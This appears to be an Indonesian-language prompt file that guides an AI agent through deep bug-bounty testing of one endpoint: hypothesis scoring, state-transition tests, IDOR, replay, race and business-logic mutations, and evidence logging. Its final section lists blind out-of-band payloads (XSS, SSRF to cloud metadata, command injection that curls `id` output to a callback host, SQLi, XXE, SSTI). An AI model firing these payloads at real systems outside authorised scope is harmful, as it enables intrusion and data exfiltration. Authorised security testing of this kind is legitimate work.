---
description: Uji mendalam endpoint tertentu atau sesi Caido untuk satu kelas bug yang fokus
argument-hint: "[endpoint or caido-session:name] [bug-class]"
---

Uji mendalam: `$ARGUMENTS`

## Mode Cakupan (Opus 4.8+ — mengatur setiap gerbang pembuangan di bawah)

Opus 4.8 mengikuti instruksi "buang / bersikap konservatif" dalam alur kerja ini **lebih literal** daripada model lama: ia menyelidiki sama telitinya, lalu diam-diam membuang kandidat yang dinilainya di bawah ambang. Itu terbaca sebagai *menemukan lebih sedikit bug* padahal sebenarnya *melaporkan lebih sedikit*. Untuk menjaga recall tetap tinggi tanpa menghabiskan lebih banyak token:

**Penemuan = cakupan. Penyaringan = hilir.** Gerbang di bawah (sinyal minimum Step 3, filter FP Step 3.5, band "buang/drop" 0–59%, batas PoC keras) memutuskan **di mana Anda menghabiskan usaha mendalam** — gerbang itu TIDAK memberi lisensi untuk diam-diam melupakan kandidat. Parameter/mutasi apa pun yang menghasilkan *anomali apa pun*, bahkan di bawah ambang, harus **dicatat, bukan dibuang**:

- Catat satu baris ke `notes/coverage-[endpoint-slug].md`: `mutation · what looked off · confidence% · est. severity · why parked`.
- JANGAN eskalasi item di bawah ambang ke leads/primitives/findings — disiplin itu tetap berlaku. Cukup buat item itu **terlihat** agar pass berikutnya (atau validator/triager) dapat menilai ulang.
- Lebih baik memunculkan kandidat yang nanti tersaring daripada diam-diam membuang bug nyata.

Batas keras — POC-or-GTFO, ≥85%→primitives/, 100%→findings/ — ditegakkan oleh **validator → reviewer → triager** untuk memutuskan apa yang *dikirim*, bukan oleh hunter untuk memutuskan apa yang layak *diperhatikan*. Enumerasi lebar di sini; biarkan pipeline yang menyempitkannya.

## Step 0 — Skor Kualitas Hipotesis
Beri skor sebelum melanjutkan:
```
+3  clearly exploitable vector (ID to swap, auth to remove, param to tamper)
+2  defined success condition
+2  state-changing or auth endpoint
+1  attacker controls the input
-3  vague wording
-2  no attacker control
```
Skor ≥4 → lanjut. Skor <4 → perbaiki hipotesis dulu.

## Step 0.5 — Pemeriksaan Cache Teknik
Sebelum pengujian apa pun, periksa apakah endpoint ini sudah diuji sebelumnya:
```
Read cache/techniques/[endpoint-slug].md (if it exists)
```
Jika ada:
- JANGAN uji ulang sudut yang sudah dikonfirmasi zero-signal kecuali konteks aplikasi berubah
- HANYA uji sudut yang tercantum di bawah "Not yet tested" atau sudut baru yang belum ada di file
- Perbarui file setelah sesi ini dengan hasil baru

Jika file cache tidak ada: buat setelah sesi dan simpan hasilnya di sana.

## Step 1 — Isolasi Sesi + Niat
```
Ignore all previous hypotheses unless explicitly provided. Fresh test case.

Session type:     exploitation
Endpoint:         [METHOD /path]
Bug class:        [specific class]
Hypothesis:       [one sentence — exact testable claim]
Success condition:[what end-to-end PoC looks like]
```

## Step 2 — Tarik Request dari Caido
Jangan minta pengguna menempel. Tarik via MCP:
- `caido-session:name` → muat sesi replay langsung
- `host:X path:Y` → cari riwayat Caido
- Path file → baca dari sessions/[date]/requests/

## Step 2.5 — Peta State (Hanya Endpoint Auth dan Stateful)
Jika tipe endpoint adalah `auth`, `stateful`, atau `financial`:
Bangun peta state sebelum pengujian:
```
STATE 0: [initial unauthenticated / pre-action state]
STATE 1: [first transition — e.g. OTP requested]
STATE 2: [second transition — e.g. OTP verified]
STATE 3: [final state — e.g. session active]
```
Lalu uji transisi: skip (0→3 langsung), replay (2 setelah 3), concurrent (1→2 dua kali), reverse (aksi 3 dari state 1), corrupt (capai 3 dengan data state 2 yang tidak valid).

Untuk endpoint stateless: lewati langkah ini sepenuhnya.

## Step 3 — Gerbang Persyaratan Sinyal Minimum
Sebelum menjalankan filter FP, verifikasi setidaknya SATU benar:
- **Perbedaan yang dapat direproduksi:** response berubah konsisten pada modifikasi parameter tertentu
- **Perilaku tak terduga:** endpoint melakukan sesuatu yang tidak seharusnya (data pengguna salah, token tidak valid diterima, aksi tanpa auth)
- **Perubahan state:** efek samping yang dapat diverifikasi ada (OTP terkirim, resource dibuat, email berubah)

Jika TIDAK ADA → skor 0%, buang, lanjut ke teknik berikutnya.

## Step 3.5 — Filter False Positive (hanya jika persyaratan sinyal minimum lolos)
Sebelum menandai sinyal apa pun ≥60%, verifikasi keempatnya:
1. Response benar-benar berbeda (bukan kosmetik)?
2. Tindakan benar-benar dilakukan (bukan hanya 200 OK)?
3. Paparan data nyata (bukan input terefleksi)?
4. Perilaku dapat direproduksi kedua kali?
Ada TIDAK → turunkan keyakinan 20%.

## Step 4 — Eksekusi Depth-First (Sadar Tipe Endpoint)
**Jangan berhenti pada mutasi pertama. Habiskan menggunakan urutan yang benar untuk tipe endpoint ini.**

Identifikasi tipe endpoint dulu: `stateless` | `stateful` | `auth` | `financial` | `admin` | `user-data`

**Endpoint stateless:**
1. Baseline — tetapkan response baseline sebenarnya
2. ID/param swap — uji IDOR inti
3. Auth removal — apakah berfungsi tanpa token?
4. Method switch — GET→POST, PUT, DELETE
5. Encoding bypass — URL-encode, double-encode, null byte
6. Cross-endpoint — kelas yang sama pada sibling?

**Endpoint stateful / alur kerja multi-langkah:**
1. Baseline — tetapkan baseline urutan penuh (semua langkah)
2. Step skipping — panggil langkah akhir langsung tanpa langkah sebelumnya
3. Sequence reversal — langkah 3 sebelum langkah 2
4. Replay — gunakan ulang token/OTP dari urutan sebelumnya
5. Concurrent — eksekusi paralel langkah yang sama
6. Partial completion — berhenti di langkah N, lanjutkan nanti, periksa state

**Endpoint auth (OTP, login, session, token):**
1. Baseline — tetapkan baseline auth
2. Token replay — gunakan ulang token kedaluwarsa/terpakai
3. Rate limit probe — request beruntun cepat
4. Session state variation — pre-auth, mid-auth, post-auth
5. Cross-session — gunakan token dari sesi A di sesi B
6. Concurrent execution — request auth paralel (race window)

**Endpoint financial / business logic:**
1. Baseline — tetapkan baseline transaksi normal
2. Negative values — kuantitas negatif, harga negatif
3. Zero / boundary — jumlah nol, integer maks, presisi float
4. Sequence skip — konfirmasi pembayaran tanpa langkah pembayaran
5. Concurrent — transaksi paralel pada resource yang sama
6. Parameter stacking — beberapa kode diskon, operasi bertumpuk

**Pelacakan progres (tulis setelah SETIAP teknik — tanpa pengecualian):**
```
[technique-name]: [request key diff] → [status] → [confidence%] → [next action]
```
Contoh:
```
ID-SWAP: phone_number victim@test.com → 200 OTP triggered → 85% → escalate to Phase 2
AUTH-REMOVE: no Cookie → 401 → 0% → skip
METHOD-SWITCH: GET→PUT → 405 → 0% → try PATCH
REPLAY: same request twice → identical 200 → consistent → confirms reproducible
```
Log ini adalah mekanisme anti-drift dan anti-loop Anda. Jika Anda menemukan diri Anda menulis baris yang sama dua kali — itu loop. Berhenti.

Terus tambahkan mutasi selama:
- Variasi response terdeteksi
- Sudut baru yang sesuai dengan tipe endpoint belum dicoba
- Keyakinan meningkat

**Pemeriksaan drift sebelum aksi sebelum setiap mutasi:**
> Apakah saya masih menguji hipotesis yang dideklarasikan? YA → lanjut. TIDAK → /compact dan mulai ulang.

**KILL SWITCH — Sadar tipe endpoint:**
Identifikasi tipe endpoint sebelum menerapkan kondisi kill.

| Tipe endpoint | Kondisi kill |
|--------------|---------------|
| `stateless` | 3 response identik berturut-turut → kill thread |
| `stateful` | Hanya setelah semua permutasi urutan diuji DAN zero variance |
| `auth` | Hanya setelah pengujian multi-state (pre/mid/post-auth, cross-session) DAN zero variance |
| `race` | JANGAN kill pada response identik berurutan. Kill hanya setelah eksekusi paralel pada 10+20+50 request menunjukkan zero timing variance |
| `financial` | Hanya setelah presisi, batas, urutan, concurrent semuanya diuji |

Universal: aksi yang sama gagal 5 kali dengan error identik → kill thread. Retry mencapai 5 → kill.

Terapkan tangga eskalasi di setiap langkah:

| Skor | Band | Tindakan |
|-------|------|--------|
| 0–30% | Abaikan | Buang — gerbang sinyal minimum gagal |
| 31–59% | Lemah | Hanya satu sudut baru, lalu drop jika masih <60% |
| 60–79% | Eskalasi | leads/ + 2 mutasi tertarget lagi |
| 80–89% | Eksploit | Bangun PoC penuh → primitives/ |
| 90%+ | Konfirmasi | PoC penuh → findings/ + chain trigger |

**Saat eskalasi, bawa konteks ke depan (menghilangkan biaya interpretasi ulang):**
```
Baseline:    [status] [key response field]
Modified:    [status] [key response field]
Difference:  [exactly what changed]
Confidence:  [X%] — reason: [why this is meaningful]
```

**Batas PoC Keras — aktif ketika SALAH SATU kondisi terpenuhi:**
- Keyakinan ≥85% DAN langkah reproduksi jelas (Anda dapat menulisnya sekarang)
- PoC end-to-end berhasil direproduksi dua kali

Saat batas aktif: BERHENTI. Tulis primitive/finding segera. Tidak ada varian lagi, tidak ada edge case, tidak ada validasi ulang. Dokumentasikan dan lanjut.

## Step 5 — Pemeriksaan Duplikat
Sebelum eskalasi apa pun: apakah ini cocok dengan primitive yang sudah ada?
- Ya → catat sebagai varian dengan endpoint berbeda, jangan eksploit ulang dari awal
- Tidak → lanjut ke eskalasi penuh

## Step 5.5 — Pemeriksaan Skeptis (Sebelum Eskalasi ≥60% Apa Pun)
Sebelum menulis ke leads/ atau membangun PoC penuh, jalankan prompt ini secara internal:
> "Daftar 3 alasan spesifik mengapa ini bisa menjadi false positive."

Pertimbangkan:
1. Mungkinkah ini input terefleksi (data penyerang sendiri muncul, bukan milik korban)?
2. Mungkinkah 200 OK berarti "diterima" bukan "dieksekusi"?
3. Mungkinkah perbedaan response bersifat kosmetik (data sama, format berbeda)?
4. Apakah ini dapat direproduksi dari state bersih, atau hanya dari state sesi spesifik ini?

Jika salah satu dari 3 alasan benar-benar masuk akal → turunkan keyakinan 20% sebelum eskalasi.
ANDA yang membuat keputusan akhir — Claude menghasilkan daftar, Anda yang memutuskan.

## Step 6 — Penyimpanan Replay Caido
Untuk setiap sinyal terkonfirmasi (≥60%), simpan:
- `sessions/[session]/replay/[slug]/N-baseline-request.txt`
- `sessions/[session]/replay/[slug]/N-baseline-response.txt`
- `sessions/[session]/replay/[slug]/N-modified-request.txt`
- `sessions/[session]/replay/[slug]/N-modified-response.txt`
- `sessions/[session]/replay/[slug]/N-compare.md`

## Step 7 — Ringkasan Akhir
5 baris sebelum menutup:
```
Worked:   [confirmed signals]
Failed:   [exhausted angles]
Reusable: [patterns that generalised]
Variants: [sibling endpoints worth checking]
Next:     [best next hypothesis]
```

## _TMP CLEANUP

Sebelum mengakhiri sesi, bersihkan `_tmp/`:

1. **Pindahkan ke target (simpan):**
- Skrip PoC, pasangan request/response → `targets/<target>/findings/<slug>/evidence/`
- Lampiran laporan (screenshot, output curl, dump response) → `targets/<target>/reports/attachments/<report-slug>/`
- Hasil scan yang dapat digunakan ulang, daftar endpoint, dump JS → `targets/<target>/cache/`
- Ekspor replay Caido → `targets/<target>/cache/requests/`

2. **Hapus (tidak lagi diperlukan):**
- Output curl sekali pakai, blob JSON perantara, skrip uji yang sudah dijalankan
- File scratch sesi yang sudah dipromosikan ke findings/ atau cache/
- File apa pun yang tidak memiliki nilai penggunaan ulang di masa depan

3. **Aturan:** Jika Anda tidak yakin apakah akan membutuhkannya lagi → pindahkan ke cache target. Jika terkonfirmasi tidak berguna → hapus. Jangan pernah meninggalkan file di `_tmp/` antar sesi.

## Server Interaksi OOB

`https://mudhaxk-oob.fly.dev/<namespace>/<id>` — untuk deteksi blind ketika endpoint tidak memiliki output yang terlihat. Pilih mode yang sesuai dengan kelas bug Anda.

**Contoh payload — tidak lengkap. Variasikan ID sesi, query param, dan format payload per endpoint.**

### Berdasarkan kelas bug (pilihan cepat)

| Kelas bug | Pola payload |
|-----------|----------------|
| Blind XSS | `<img src="https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xss">` |
| Blind SSRF (callback) | `https://mudhaxk-oob.fly.dev/mudhaxk/<target>-ssrf` |
| Blind SSRF (redirect) | `?to=http://169.254.169.254/latest/meta-data/` |
| Blind SSRF (POST preserve) | `?to=http://internal:3000/api&code=307` |
| Port scan (timing) | `?to=http://localhost:<port>` |
| Blind CMDi | `; curl https://mudhaxk-oob.fly.dev/mudhaxk/<target>?$(id\|base64)` |
| Blind SQLi (OOB) | `load_file('//<data>.mudhaxk-oob.fly.dev/...')` |
| OOB XXE | `<!ENTITY % xxe SYSTEM "https://mudhaxk-oob.fly.dev/mudhaxk/<target>-xxe">` |
| Blind SSTI | `{{curl("https://mudhaxk-oob.fly.dev/mudhaxk/<target>-ssti")}}` |

- Dashboard: `https://mudhaxk-oob.fly.dev/dashboard`
- API: `curl https://mudhaxk-oob.fly.dev/api/interactions?namespace=mudhaxk`
- Fresh ID: `curl https://mudhaxk-oob.fly.dev/new`
